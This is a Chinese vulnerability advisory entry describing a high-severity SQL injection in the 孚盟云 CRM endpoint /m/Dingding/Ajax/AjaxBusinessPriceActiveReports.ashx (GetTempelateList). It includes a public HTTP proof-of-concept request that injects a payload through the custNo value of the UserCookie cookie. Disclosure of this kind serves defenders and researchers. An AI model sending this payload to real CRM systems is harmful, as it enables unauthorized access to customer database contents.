---
title: 孚盟云CRM /m/Dingding/Ajax/AjaxBusinessPriceActiveReports.ashx GetTempelateList SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 孚盟云
product: 孚盟云CRM
published: '2026-03-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/1H6vB2iX9OpftGdLcGDplFjjXBo1K9FCdHuBRGkRL2HS7bqeziSfzKIniyXmGEJ97LHPj--kBXbNf80iyn8MU7Kd_nn_26_x3045AbeqoI9mJLuqvnuInyoHwNxI2c5H3HzLPXbOWkhre0CIiL1PIu4ovjujIk2s
references:
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxBusinessPriceActiveReports-sqli.html
- https://ddpoc.com/DVB-2026-10662.html
---

# 孚盟云CRM /m/Dingding/Ajax/AjaxBusinessPriceActiveReports.ashx GetTempelateList SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1H6vB2iX9OpftGdLcGDplFjjXBo1K9FCdHuBRGkRL2HS7bqeziSfzKIniyXmGEJ97LHPj--kBXbNf80iyn8MU7Kd_nn_26_x3045AbeqoI9mJLuqvnuInyoHwNxI2c5H3HzLPXbOWkhre0CIiL1PIu4ovjujIk2s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：孚盟云CRM
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

孚盟云 CRM 系统中，&nbsp;/m/Dingding/Ajax/AjaxBusinessPriceActiveReports.ashx 接口的&nbsp;GetTempelateList&nbsp;方法存在 SQL 注入漏洞，该接口在处理用户传入参数时未进行有效的过滤和参数化处理，攻击者可构造恶意 SQL 语句注入后台数据库查询，从而在未授权的情况下获取数据库中的敏感信息。

## PoC

```http
POST /m/Dingding/Ajax/AjaxBusinessPriceActiveReports.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 23
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Connection: close
Cookie: UserCookie={"custNo":"1')"}

action=GetTempelateList
```

独立文件：[`pocs/2026/2026_孚盟云crm-m-dingding-ajax-ajaxbusinesspriceactivereports-ashx-gettempelatelist-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云crm-m-dingding-ajax-ajaxbusinesspriceactivereports-ashx-gettempelatelist-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxBusinessPriceActiveReports-sqli.html
- https://ddpoc.com/DVB-2026-10662.html
